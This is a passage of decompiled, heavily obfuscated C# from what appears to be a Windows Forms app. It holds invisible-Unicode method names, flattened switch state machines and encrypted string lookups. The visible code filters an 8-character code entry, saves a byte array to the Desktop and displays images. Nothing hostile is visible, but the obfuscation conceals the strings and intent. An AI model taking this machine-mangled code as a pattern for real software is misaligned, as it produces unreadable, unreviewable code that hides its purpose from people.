		static void _200F_202D_206B_202B_202D_202D_200B_206E_206D_202E_206D_206C_200D_202D_200F_206A_206A_206E_202E_202A_200B_200D_206D_200E_202E_200C_206A_200C_200B_200F_200F_200F_202C_200D_200D_202B_206B_206B_202A_200E_202E(Control P_0, bool P_1)
		{
			P_0.Enabled = P_1;
		}

		static string _202D_202A_200D_202A_202A_200F_202C_206D_206D_202A_200F_206F_200D_206E_200F_202E_200D_202D_200F_202A_200E_206B_200D_202C_200E_206D_202C_202D_200D_206F_206C_200B_206E_200D_200D_206F_200F_202A_200E_200E_202E(Control P_0)
		{
			return P_0.Text;
		}

		static System.Windows.Forms.Timer _200B_200C_206E_206B_200D_200D_206D_200B_206E_202C_200E_200D_206E_206A_202A_202C_206E_202C_202A_202D_202B_206D_206F_200C_200E_200E_202A_200E_200C_200B_202A_202B_200D_206E_202B_202A_200E_200B_200C_200C_202E()
		{
			return new System.Windows.Forms.Timer();
		}

		static void _202C_202A_200E_206C_200B_200B_202A_200F_200E_200E_206D_202C_202E_200E_202D_202D_202D_206A_200B_200B_206B_200D_206D_206F_200D_200B_206F_200C_206C_200E_206E_202D_200B_200E_206A_202C_202D_206C_200B_202B_202E(System.Windows.Forms.Timer P_0, int P_1)
		{
			P_0.Interval = P_1;
		}

		static void _202C_202D_200E_202B_200F_202A_202B_202D_200E_202B_200C_206A_200F_202E_206C_206D_200B_200C_202E_206F_202D_206E_200E_202B_200B_206E_200D_206A_202C_206B_202D_206C_200D_206E_202E_206A_202C_206B_202E_200F_202E(System.Windows.Forms.Timer P_0, EventHandler P_1)
		{
			P_0.Tick += P_1;
		}

		static void _200F_202E_206D_202C_206D_206F_202B_200C_206D_206C_200D_200C_200D_202E_206A_202C_202E_202A_202C_200F_206F_202B_202D_200B_206B_206C_200E_206D_206B_200B_202E_200C_200C_200C_200D_200F_202B_200C_200E_202A_202E(System.Windows.Forms.Timer P_0)
		{
			P_0.Start();
		}

		static void _202E_206D_200D_200D_206E_200C_202A_202A_202D_200D_202D_202C_200B_206B_200E_200D_200F_202C_206A_200E_206F_200F_202C_200B_206B_202C_206B_202C_206F_206A_206B_200E_206D_206F_200C_200E_206B_206E_200D_200D_202E(Control P_0, bool P_1)
		{
			P_0.Visible = P_1;
		}

		static string _200F_202B_206C_200E_200D_202A_202D_206F_202D_206C_206B_206E_202E_206F_200B_202C_206C_206B_206D_200B_202E_206E_206A_206B_200F_206D_206A_200E_200F_202A_206D_206C_200F_206B_202C_202E_206A_206E_206D_200F_202E(object P_0, object P_1, object P_2)
		{
			return string.Concat(P_0, P_1, P_2);
		}

		static int _202C_200B_202C_202A_206B_200F_200D_200D_206B_202C_200B_206A_202E_206A_202E_202C_200D_206C_206B_206E_202A_202B_200C_200D_200C_200E_206F_200C_206E_200D_200F_206E_200D_200B_206E_200B_202D_206C_202E_200F_202E(string P_0)
		{
			return P_0.Length;
		}

		static void _202C_202D_200D_206E_200B_202B_206D_206E_206A_200F_200F_202D_202A_200B_200F_206F_200F_200F_206E_200E_200B_206E_202E_202D_206B_200C_206D_200C_200F_202D_200F_206C_202B_206F_206F_206C_200D_202B_206F_202E(TextBoxBase P_0)
		{
			P_0.SelectAll();
		}

		static string _202D_206A_206F_200E_206A_202C_200B_202B_202D_200D_202B_206E_206F_200E_202B_206A_206F_200F_200B_206F_206A_206B_206F_206C_200F_200F_202B_206F_200D_206A_202E_206C_200F_200D_200E_200D_202A_202D_202D_202C_202E(string P_0)
		{
			return P_0.Trim();
		}

		static Thread _200F_206E_200E_200D_202C_200B_200C_206A_206E_206A_202D_206B_200E_206B_206E_206D_200D_206E_200F_206D_202B_200C_206B_202A_202E_206D_206A_206F_200F_200F_206B_200D_202C_200B_206D_206E_206B_200F_202D_202A_202E(ThreadStart P_0)
		{
			return new Thread(P_0);
		}

		static void _202B_200E_200C_202C_206C_202D_200D_200F_200C_206B_202D_202A_202D_202C_206F_202B_202D_200B_206C_206A_202C_200C_200F_202D_202E_200D_200B_206C_200B_202D_202D_206C_200E_202A_202B_206F_200D_202E_206C_200D_202E(Thread P_0, bool P_1)
		{
			P_0.IsBackground = P_1;
		}

		static void _200D_206E_200F_200F_206E_200B_206D_202A_200D_206C_206B_202E_202E_202A_206B_206D_200C_200C_202A_202D_206B_206D_202A_206F_206B_206B_206D_200C_200B_206F_202C_202B_202E_200E_200C_200D_202B_202B_200C_200F_202E(Thread P_0)
		{
			P_0.Start();
		}

		static Keys _202B_200B_206E_206F_200B_206B_206F_206D_202C_206D_202D_206C_202A_200B_200F_206B_200D_206B_202C_202E_206F_200F_206B_206E_206B_200C_206F_206B_202A_206E_202C_200C_202B_200D_206A_206E_202E_206B_200D_200E_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static void _206D_200E_206F_202E_202B_206F_206B_200F_202E_206A_200B_200C_200E_206A_200C_206F_202E_200D_202B_202E_200D_202E_206F_200F_206A_200B_206D_206D_206B_200C_202D_206F_202B_206B_202B_206F_200F_206F_200D_202B_202E(KeyEventArgs P_0, bool P_1)
		{
			P_0.SuppressKeyPress = P_1;
		}

		static int _206A_206C_200F_206C_206D_206B_200C_206D_206D_206D_206C_202B_206C_202A_202C_202C_200C_202E_202D_200D_206A_202C_206C_200E_200F_202B_200E_200D_202A_202C_206C_200D_202E_202C_206B_202A_206A_202D_200F_206F_202E(TextBoxBase P_0)
		{
			return P_0.SelectionStart;
		}

		static bool _200B_202D_206D_202B_206B_206C_200E_206F_200C_202B_206D_206F_202D_202B_200C_200C_206D_202A_206F_200C_202C_200E_202A_202B_200F_206D_202E_200C_202D_206A_206B_206B_202D_206C_202E_206A_200C_202B_206C_206E_202E(string P_0, string P_1)
		{
			return P_0 != P_1;
		}

		static void _206F_200E_206F_200D_206D_200C_206B_202C_202A_202E_206D_202B_206D_206C_200F_202D_200E_202B_206C_202D_200D_202D_202E_202C_202C_202C_206A_206A_206F_202E_200F_202E_206B_206E_206B_200E_200B_206E_202D_200C_202E(TextBoxBase P_0, int P_1)
		{
			P_0.SelectionStart = P_1;
		}

		static string _200F_202C_202C_206A_202B_200E_200C_206A_202C_202A_206E_206F_200E_206B_206A_206F_206D_206C_202A_202D_206A_200D_202E_200F_206A_202D_202C_206C_202A_202A_200E_200E_206C_206F_206A_206A_206E_200B_200E_206D_202E(string P_0, string P_1, string P_2)
		{
			return P_0.Replace(P_1, P_2);
		}

		static int _202B_206C_202A_206A_206C_206F_202B_206B_206F_206D_206A_202C_206B_202A_200D_206D_200C_202C_206C_200D_200E_200E_206F_200C_206F_206B_202A_206E_206D_200F_206B_206C_206F_200E_202B_206B_202B_200D_206D_202E_202E(MouseEventArgs P_0)
		{
			return P_0.X;
		}

		static int _200B_206C_206D_206C_200C_200C_206E_202C_206A_202E_206C_202D_206C_206D_200B_200E_206F_206C_200D_206A_200F_206F_200F_200E_206B_200B_200B_206B_200B_206A_202A_206E_206E_206E_206F_202D_206A_202A_206C_202E(MouseEventArgs P_0)
		{
			return P_0.Y;
		}

		static int _206B_202A_206E_200F_202A_200D_202E_202C_200B_206B_202E_202A_206E_206F_206F_202D_202C_206B_200B_206D_202B_200F_202B_206D_202A_200B_206D_202E_206E_200D_200B_202B_206A_200E_202D_202C_202C_202B_200E_202C_202E(Control P_0)
		{
			return P_0.Left;
		}

		static void _206C_202E_200E_200C_206A_200C_206F_206E_200F_202A_202C_202B_202C_202B_202E_202C_202A_202D_206D_206D_200B_200B_200F_200B_202D_200C_200E_202B_206C_200C_206A_202C_202C_202B_206D_202B_206E_202E_200B_202C_202E(Control P_0, int P_1)
		{
			P_0.Left = P_1;
		}

		static int _206C_206F_200D_206A_202C_202A_202E_206B_202A_202C_200F_206F_206B_202E_206B_206E_202B_206C_202E_202E_200D_200E_200F_200F_206F_200D_206C_202E_206C_202E_206E_206A_202E_206A_200F_202D_200F_202A_202B_202D_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _206D_202C_200B_200E_202D_206A_200F_202E_202B_206B_206D_200E_202C_202D_206E_206B_202B_202A_206E_202B_206E_206B_206F_202A_202E_206C_206C_200B_202E_200E_206E_200C_202D_206F_206A_202A_200F_202A_200C_206E_202E(Control P_0, int P_1)
		{
			P_0.Top = P_1;
		}

		static void _202E_200D_202B_202C_202B_206F_200D_200B_202C_202D_206B_200D_200E_202C_200C_200C_202C_202A_202E_200E_202D_200C_206C_202E_202B_206E_200F_206B_202C_202A_200F_206D_206E_206F_200B_200C_206F_200D_206A_200F_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _202B_206A_202B_200C_206E_206D_202B_202C_202B_206B_206E_206F_202D_202B_200E_202B_202E_200B_200E_206A_200F_206E_200B_202A_202C_202C_206C_206F_200C_200D_206B_200E_202D_206B_202A_206F_206A_206A_206B_202C_202E(Form P_0)
		{
			P_0.Close();
		}
	}

	[CompilerGenerated]
	private sealed class _gL
	{
		public Form _5b;

		public TextBox _Fk;

		public void _Fm(object P_0, EventArgs P_1)
		{
			int selectionStart = _Fk.SelectionStart;
			string text = _Fk.Text;
			StringBuilder stringBuilder = new StringBuilder();
			int num5 = default;
			char c = default;
			int num6 = default;
			string text2 = default;
			while (true)
			{
				int num = -2033692440;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1216395493)) % 27)
					{
					case 9u:
						break;
					default:
						return;
					case 8u:
						_Fk.Text = stringBuilder.ToString();
						num5 = selectionStart + (_Fk.Text.Length - text.Length);
						num = (int)(num2 * 681821329) ^ -1046381780;
						continue;
					case 11u:
						num5 = 0;
						num = (int)((num2 * 574484577) ^ 0x47C07B5B);
						continue;
					case 3u:
					{
						int num23;
						int num24;
						if (c <= '9')
						{
							num23 = -1591289265;
							num24 = num23;
						}
						else
						{
							num23 = -873741704;
							num24 = num23;
						}
						num = num23 ^ (int)(num2 * 486147154);
						continue;
					}
					case 24u:
					{
						int num18;
						if (stringBuilder.ToString() != _Fk.Text)
						{
							num = -1342188289;
							num18 = num;
						}
						else
						{
							num = -1815349825;
							num18 = num;
						}
						continue;
					}
					case 7u:
					{
						int num17;
						if (c == '1')
						{
							num = -1573925345;
							num17 = num;
						}
						else
						{
							num = -2130085021;
							num17 = num;
						}
						continue;
					}
					case 6u:
					{
						int num9;
						if (c >= 'A')
						{
							num = -1491885921;
							num9 = num;
						}
						else
						{
							num = -1081864074;
							num9 = num;
						}
						continue;
					}
					case 5u:
						stringBuilder.Length = 8;
						num = (int)(num2 * 1557308672) ^ -801157236;
						continue;
					case 2u:
						num = ((int)num2 * -601969284) ^ 0x74B99775;
						continue;
					case 20u:
					{
						int num20;
						if (num6 >= text2.Length)
						{
							num = -1020522077;
							num20 = num;
						}
						else
						{
							num = -830151512;
							num20 = num;
						}
						continue;
					}
					case 12u:
						stringBuilder.Append(c);
						num = -1251694632;
						continue;
					case 4u:
					{
						int num13;
						int num14;
						if (num5 < 0)
						{
							num13 = -1916467464;
							num14 = num13;
						}
						else
						{
							num13 = -1715286280;
							num14 = num13;
						}
						num = num13 ^ (int)(num2 * 935703891);
						continue;
					}
					case 14u:
						c = '2';
						num = -368697734;
						continue;
					case 22u:
						num6++;
						num = -2036198523;
						continue;
					case 26u:
					{
						int num10;
						if (c >= '2')
						{
							num = -356200117;
							num10 = num;
						}
						else
						{
							num = -1251694632;
							num10 = num;
						}
						continue;
					}
					case 13u:
						num5 = _Fk.Text.Length;
						num = (int)((num2 * 1517732159) ^ 0x7A67AAB5);
						continue;
					case 19u:
					{
						int num21;
						int num22;
						if (stringBuilder.Length > 8)
						{
							num21 = -1346785781;
							num22 = num21;
						}
						else
						{
							num21 = -758440300;
							num22 = num21;
						}
						num = num21 ^ ((int)num2 * -1177681771);
						continue;
					}
					case 16u:
					{
						int num19;
						if (num5 <= _Fk.Text.Length)
						{
							num = -32383690;
							num19 = num;
						}
						else
						{
							num = -1639418970;
							num19 = num;
						}
						continue;
					}
					case 25u:
					{
						int num15;
						int num16;
						if (c == 'I')
						{
							num15 = 2139201807;
							num16 = num15;
						}
						else
						{
							num15 = 1777890784;
							num16 = num15;
						}
						num = num15 ^ ((int)num2 * -2023730434);
						continue;
					}
					case 0u:
					{
						char c2 = text2[num6];
						c = char.ToUpperInvariant(c2);
						num = -115520997;
						continue;
					}
					case 1u:
					{
						int num11;
						int num12;
						if (c <= 'Z')
						{
							num11 = -233003517;
							num12 = num11;
						}
						else
						{
							num11 = -1842280038;
							num12 = num11;
						}
						num = num11 ^ (int)(num2 * 1884890075);
						continue;
					}
					case 10u:
						_Fk.SelectionStart = num5;
						num = -1815349825;
						continue;
					case 23u:
					{
						int num7;
						int num8;
						if (c != 'O')
						{
							num7 = -658682804;
							num8 = num7;
						}
						else
						{
							num7 = -1322952821;
							num8 = num7;
						}
						num = num7 ^ (int)(num2 * 1700515767);
						continue;
					}
					case 18u:
						text2 = text;
						num6 = 0;
						num = (int)((num2 * 1901385575) ^ 0x27E0D49A);
						continue;
					case 15u:
					{
						int num3;
						int num4;
						if (c != '0')
						{
							num3 = -1507454879;
							num4 = num3;
						}
						else
						{
							num3 = -1297546819;
							num4 = num3;
						}
						num = num3 ^ ((int)num2 * -439728620);
						continue;
					}
					case 17u:
						c = '3';
						num = -1269425424;
						continue;
					case 21u:
						return;
					}
					break;
				}
			}
		}

		public void _vB(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = -689964790;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1333494709)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						goto IL_002c;
					case 2u:
						return;
					}
					break;
					IL_002c:
					_5b.DialogResult = DialogResult.Cancel;
					_5b.Close();
					num = (int)((num2 * 861992868) ^ 0x3FEB4D87);
				}
			}
		}

		public void _Xi(object P_0, EventArgs P_1)
		{
			try
			{
				_Fk.Focus();
				_Fk.SelectAll();
			}
			catch
			{
			}
		}

		static int _206F_206A_206D_202A_202A_200C_206A_206B_206D_200F_202B_206E_206A_200F_202D_206E_206D_200C_200B_206F_202E_202C_200E_206E_202E_200D_206E_200C_202E_206A_206F_200D_202D_206A_202D_200F_200F_206F_206E_200E_202E(TextBoxBase P_0)
		{
			return P_0.SelectionStart;
		}

		static string _206E_200F_206A_206A_202E_206C_200C_200F_206E_206D_206F_206D_200B_202E_206C_202C_206A_202C_202D_200F_206B_206B_202C_200E_200F_206A_206C_206D_200B_206F_200F_206F_200F_202C_206C_200D_202C_206F_202A_200F_202E(Control P_0)
		{
			return P_0.Text;
		}

		static StringBuilder _202C_202A_202E_200F_200E_200D_202B_206C_200B_202E_206A_206D_202B_206C_206A_206C_200E_200E_202C_202D_202B_202B_202E_202D_202B_200F_206D_200D_206A_206A_202B_206A_202A_206E_206A_200C_206B_200B_200F_202C_202E()
		{
			return new StringBuilder();
		}

		static char _200D_202E_202A_200E_200E_202E_200E_206A_202C_202C_206A_202A_202A_202B_206C_202A_202C_200C_206A_200D_200C_202E_200F_206B_202C_200C_200C_206B_200D_200C_202B_202C_200B_202D_200F_202B_206E_202B_206F_202E(string P_0, int P_1)
		{
			return P_0[P_1];
		}

		static StringBuilder _206D_200C_206C_206F_200C_206D_202D_202C_200F_200D_200D_202D_202A_202C_206B_200E_206A_202E_202E_202B_202E_200D_200C_202E_200F_202A_200E_206F_200B_202E_202D_206D_202A_200E_206E_206B_202B_206D_206B_206F_202E(StringBuilder P_0, char P_1)
		{
			return P_0.Append(P_1);
		}

		static int _200C_200E_202D_206C_200D_200F_206C_206D_200B_200D_200B_206D_200F_200F_200D_200D_202B_202B_202A_206F_200F_200C_206F_202C_206E_202B_202E_206D_202B_206B_206E_206E_200C_206F_206C_206E_206D_200B_200C_202E(string P_0)
		{
			return P_0.Length;
		}

		static int _200E_200E_202D_200C_206C_200E_206E_202C_200E_206B_206E_200B_206E_202A_200E_200F_200D_200E_202D_206A_200D_202A_200C_206A_202C_202E_206E_200F_206F_200E_200B_206C_200D_200F_200C_206F_200D_206B_206F_200D_202E(StringBuilder P_0)
		{
			return P_0.Length;
		}

		static void _202B_200D_206C_202B_206E_206F_202D_202A_206B_200F_206A_206A_206E_200D_202A_200D_202B_206A_202B_206C_202E_206E_206E_200E_200D_202A_202A_206A_202B_206E_206B_200B_200B_202C_202A_202A_200B_206B_202E_202E_202E(StringBuilder P_0, int P_1)
		{
			P_0.Length = P_1;
		}

		static string _200B_206C_202E_206C_202C_202D_200D_200E_200B_202A_202C_200C_200E_206A_200D_200F_200C_200D_206A_200E_202D_206F_202C_202C_200E_202D_202B_200E_200F_206A_200E_202B_206D_206B_200C_206F_202B_206C_206A_206B_202E(object P_0)
		{
			return P_0.ToString();
		}

		static bool _200D_206C_200C_200C_200C_200C_202B_200E_202E_202C_206C_206E_200C_206E_200D_202A_202A_206B_200E_200C_202E_206B_200E_202E_202E_202A_202A_200B_202E_200D_206E_206B_206F_206F_200B_206C_200F_200E_200E_206D_202E(string P_0, string P_1)
		{
			return P_0 != P_1;
		}

		static void _206B_200D_200D_206A_202A_202B_206F_200C_202C_206A_200D_200E_202B_206C_202D_200E_200B_200D_206A_200D_206B_202D_200D_202A_200F_206F_200C_206D_200C_200F_202D_200F_206A_200E_200F_202B_202B_202E_202A_202E(Control P_0, string P_1)
		{
			P_0.Text = P_1;
		}

		static void _206B_206E_202C_206A_202E_206B_206A_206C_206C_200B_206A_202B_206E_202A_206C_206D_202B_206D_206C_206A_206A_200E_202C_202D_202E_200C_200B_202D_200E_202B_202E_206A_206D_200C_202A_206B_206D_202D_202B_200C_202E(TextBoxBase P_0, int P_1)
		{
			P_0.SelectionStart = P_1;
		}

		static Keys _206B_202B_206E_206A_200B_206A_206E_206E_202D_206B_200D_200B_206E_202C_206B_200F_202B_206B_200B_202B_206F_202A_200F_202D_206D_206A_206B_200C_200C_200B_202D_206B_200E_206E_202C_206F_200F_206C_200C_200D_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static void _200D_200B_206C_206E_206A_200E_200E_200F_202A_200C_206B_206C_202A_200B_206A_206D_200B_206E_200F_202C_202C_202D_206D_206B_206F_202E_206C_200C_202D_200C_200B_200C_206F_200B_200C_206B_202E_202A_200C_200E_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _200E_200F_200D_206A_202D_206B_206D_200C_206A_202B_200B_200B_206B_200B_206A_200E_206E_200E_206E_206F_206F_206E_200E_200F_206A_206F_206C_202C_202E_200C_200D_202C_200F_200E_200B_206E_206D_206D_206F_206B_202E(Form P_0)
		{
			P_0.Close();
		}

		static bool _200F_206B_200C_206A_200D_200B_202E_202B_206A_202A_200D_206B_200C_206C_200D_206F_200E_200F_202D_202D_200C_202D_206E_206E_200D_206E_200E_202B_206B_200C_200F_206C_202C_200E_202C_206E_206C_202B_206C_206A_202E(Control P_0)
		{
			return P_0.Focus();
		}

		static void _202E_206E_206A_206A_200D_206B_200C_206B_200E_206B_206B_202A_206F_206B_202D_206A_200C_206A_200B_200F_202B_200F_206B_206B_206F_206B_206E_206F_200C_206A_206E_206A_200F_206B_202D_206D_206C_200D_206B_206C_202E(TextBoxBase P_0)
		{
			P_0.SelectAll();
		}
	}

	[CompilerGenerated]
	private sealed class _eC
	{
		private sealed class _gk
		{
			public _eC _AG;

			public Form _9G;

			public void _JB(object P_0, EventArgs P_1)
			{
				_9G.Close();
			}

			static void _200C_206D_202A_206F_202C_200B_206D_200E_202D_202E_200C_202C_202C_206C_202D_202D_202A_202B_200F_206D_200D_200D_200B_200D_200E_200B_200C_202D_200F_202D_202B_202B_200B_202C_202C_206E_206E_200B_200D_202E(Form P_0)
			{
				P_0.Close();
			}
		}

		private sealed class _kd
		{
			public _eC _i;

			public byte[] _QH;

			public Form _MH;

			public Button _ji;

			[MethodImpl(MethodImplOptions.NoInlining)]
			public void _Dm(object P_0, EventArgs P_1)
			{
				try
				{
					string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory);
					string path = Path.Combine(folderPath, ((_i._vD == 0) ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-364382507) : _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1840407566)) + _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(888623457));
					File.WriteAllBytes(path, _QH);
					_ji.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1373420389);
				}
				catch
				{
				}
			}

			public void _Lm(object P_0, EventArgs P_1)
			{
				_MH.Close();
			}

			public void _wI(object P_0, KeyEventArgs P_1)
			{
				if (P_1.KeyCode != Keys.Escape)
				{
					return;
				}
				while (true)
				{
					int num = 722260219;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ 0x607CF678)) % 3)
						{
						case 0u:
							break;
						default:
							return;
						case 2u:
							goto IL_002c;
						case 1u:
							return;
						}
						break;
						IL_002c:
						_MH.Close();
						num = (int)(num2 * 1752613929) ^ -1154191303;
					}
				}
			}

			static string _200F_206D_206B_206D_202D_200B_200C_202C_202A_206A_200C_200F_206D_206D_200B_202D_200B_206B_206E_206E_202B_200C_200F_202E_202D_200D_206E_206A_202E_200D_200B_206A_206D_202A_202D_200F_206A_206D_202B_206D_202E(Environment.SpecialFolder P_0)
			{
				return Environment.GetFolderPath(P_0);
			}

			static string _200E_200F_206D_206F_200D_200B_202E_202E_200E_202D_200B_202B_206C_206E_202A_202A_206A_202E_202B_202B_200D_206D_202C_200E_202B_206F_206B_200F_206A_202D_200E_206F_200E_200C_202A_206F_202D_200B_202A_200E_202E(string P_0, string P_1)
			{
				return P_0 + P_1;
			}

			static string _202D_202A_206A_202C_200D_206E_206D_202E_202D_200C_206E_200C_206A_206A_202C_202D_202A_202C_200F_206F_200B_202B_202B_200D_206D_206F_206D_202A_200B_202A_206B_200F_202D_202A_206C_200F_206B_206F_200F_202E(string P_0, string P_1)
			{
				return Path.Combine(P_0, P_1);
			}

			static void _206A_200B_206E_206C_200D_200B_206D_200C_206F_200C_202E_202C_206B_206B_202A_200C_206E_206D_206C_200F_202D_206C_200B_202D_206F_206E_206B_202E_206C_202A_206C_206C_206A_200B_200B_200B_202B_200C_206A_202C_202E(string P_0, byte[] P_1)
			{
				File.WriteAllBytes(P_0, P_1);
			}

			static void _200F_202C_202C_202E_200F_202D_200C_206B_200D_200C_206F_200B_200D_206E_202E_206F_202B_202C_202B_206F_202D_200D_200B_206E_202B_202B_206F_202C_206F_206B_202A_206C_206B_206A_200C_206F_202D_200B_206F_206E_202E(Control P_0, string P_1)
			{
				P_0.Text = P_1;
			}

			static void _200C_202E_200C_206F_200B_200F_206C_202A_206E_206A_200D_202D_200E_202E_206A_206B_202C_206F_200F_206C_206F_206D_206E_206F_206F_206A_200E_206F_200D_202E_200D_206D_202C_200C_206B_200B_206B_202E_202B_202D_202E(Form P_0)
			{
				P_0.Close();
			}

			static Keys _206B_202B_200E_200B_200B_202E_206D_200E_202E_206C_200F_202B_206E_206A_200C_202A_202A_202A_206F_206F_202A_200E_206A_206B_200F_202E_200C_200C_200D_202B_200B_206E_202D_202E_206B_200C_202D_206A_202C_202E(KeyEventArgs P_0)
			{
				return P_0.KeyCode;
			}
		}

		private sealed class _SA
		{
			public _eC _PJ;

			public byte[] _Lh;

			public byte[] _DJ;

			[MethodImpl(MethodImplOptions.NoInlining)]
			public void _iC()
			{
				if (_PJ._Hb == null)
				{
					return;
				}
				while (true)
				{
					int num = -71585724;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -408564635)) % 4)
						{
						case 3u:
							break;
						default:
							return;
						case 1u:
							_PJ._Hb.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(347081753);
							num = -1247374613;
							continue;
						case 2u:
							_PJ._Hb.Visible = true;
							num = ((int)num2 * -1669611442) ^ -1049203519;
							continue;
						case 0u:
							return;
						}
						break;
					}
				}
			}

			public void _Hg()
			{
				if (_Lh != null)
				{
					goto IL_0008;
				}
				goto IL_0083;
				IL_0008:
				int num = -1628803174;
				goto IL_000d;
				IL_000d:
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -180312164)) % 9)
					{
					case 3u:
						break;
					default:
						return;
					case 0u:
						_PJ._Dk();
						num = (int)(num2 * 126900088) ^ -236940801;
						continue;
					case 7u:
						goto IL_0065;
					case 2u:
						goto IL_0083;
					case 6u:
						_PJ._hl = _Lh;
						num = ((int)num2 * -1952984394) ^ 0x1FFCFC05;
						continue;
					case 8u:
						goto IL_00c2;
					case 5u:
						_PJ._tA = _DJ;
						num = (int)(num2 * 1506735936) ^ -1602129732;
						continue;
					case 1u:
						_PJ._Hb.Visible = false;
						num = ((int)num2 * -1925482249) ^ 0x7F67603C;
						continue;
					case 4u:
						return;
					}
					break;
					IL_00c2:
					int num3;
					if (_PJ._Dk != null)
					{
						num = -1349328746;
						num3 = num;
					}
					else
					{
						num = -1246420145;
						num3 = num;
					}
					continue;
					IL_0065:
					int num4;
					if (_PJ._Hb != null)
					{
						num = -2074480610;
						num4 = num;
					}
					else
					{
						num = -1173799342;
						num4 = num;
					}
				}
				goto IL_0008;
				IL_0083:
				int num5;
				if (_DJ == null)
				{
					num = -1788515972;
					num5 = num;
				}
				else
				{
					num = -1998549873;
					num5 = num;
				}
				goto IL_000d;
			}

			static void _206E_206A_202C_200D_200E_206F_200D_202E_206D_206D_206A_206A_200C_206B_206D_202C_206C_200E_200E_206A_206D_206A_202B_206D_206A_202C_200F_206A_206D_202A_206B_202B_206C_206D_206E_200D_202E_200D_206A_206B_202E(Control P_0, string P_1)
			{
				P_0.Text = P_1;
			}

			static void _200B_200B_206B_206C_200D_200E_202D_206B_202E_206F_202A_200C_206D_200F_206B_202B_206A_200E_206E_206E_202D_200D_206B_202C_200B_206E_206B_206D_202B_206C_200D_200F_200C_206D_206A_202D_202C_200D_206E_200D_202E(Control P_0, bool P_1)
			{
				P_0.Visible = P_1;
			}
		}

		public Color _Kg;

		public Color _ZB;

		public Font _X;

		public Form _NL;

		public Panel _Gk;

		public int _fM;

		public Panel _Rh;

		public Button _zd;

		public Button _MG;

		public byte[] _hl;

		public byte[] _tA;

		public Func<byte[], Image> _3i;

		public PictureBox _cg;

		public Label _Hb;

		public int _vD;

		public Action _Dk;

		public Action _jE;

		public Panel _Je;

		public Panel _oD;

		public Panel _Mj;

		public Button _OD;

		public Panel _Gd;

		public Button _VD;

		public string _G;

		public string _Zj;

		public void _jm(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Pen pen = default;
			while (true)
			{
				int num = -1337093627;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -303855112)) % 5)
					{
					case 3u:
						break;
					case 2u:
						graphicsPath = _Nd(new Rectangle(0, 0, _Gk.Width - 1, _Gk.Height - 1), 12);
						num = (int)(num2 * 2091870765) ^ -1098561824;
						continue;
					case 0u:
						pen.Dispose();
						num = (int)((num2 * 313447696) ^ 0x103736AA);
						continue;
					case 1u:
						pen = new Pen(_ZB, 1f);
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = ((int)num2 * -1147272492) ^ -1655362709;
						continue;
					default:
						graphicsPath.Dispose();
						return;
					}
					break;
				}
			}
		}

		public void _YC()
		{
			try
			{
				if (_vD != 0)
				{
					goto IL_000b;
				}
				byte[] array = _hl;
				goto IL_00b4;
				IL_00b4:
				byte[] array2 = array;
				int num;
				int num2;
				if (array2 != null)
				{
					num = -859940874;
					num2 = num;
				}
				else
				{
					num = -157358843;
					num2 = num;
				}
				goto IL_0010;
				IL_000b:
				num = -1087938810;
				goto IL_0010;
				IL_0010:
				while (true)
				{
					uint num3;
					byte[] array3;
					switch ((num3 = (uint)(num ^ -2058094610)) % 12)
					{
					case 10u:
						break;
					default:
						return;
					case 11u:
					{
						int num6;
						int num7;
						if (_Hb == null)
						{
							num6 = -1464476636;
							num7 = num6;
						}
						else
						{
							num6 = -2008069223;
							num7 = num6;
						}
						num = num6 ^ (int)(num3 * 270100899);
						continue;
					}
					case 3u:
						if (_hl == null)
						{
							num = (int)(num3 * 1673130967) ^ -138920657;
							continue;
						}
						array3 = _hl;
						goto IL_009b;
					case 0u:
						array3 = _tA;
						goto IL_009b;
					case 4u:
						goto IL_00a6;
					case 2u:
					{
						_cg.Image = null;
						int num4;
						int num5;
						if (_Hb == null)
						{
							num4 = 78324489;
							num5 = num4;
						}
						else
						{
							num4 = 1018464157;
							num5 = num4;
						}
						num = num4 ^ (int)(num3 * 1842505081);
						continue;
					}
					case 8u:
						goto IL_00fc;
					case 1u:
						_cg.Image = _3i(array2);
						num = -209957287;
						continue;
					case 9u:
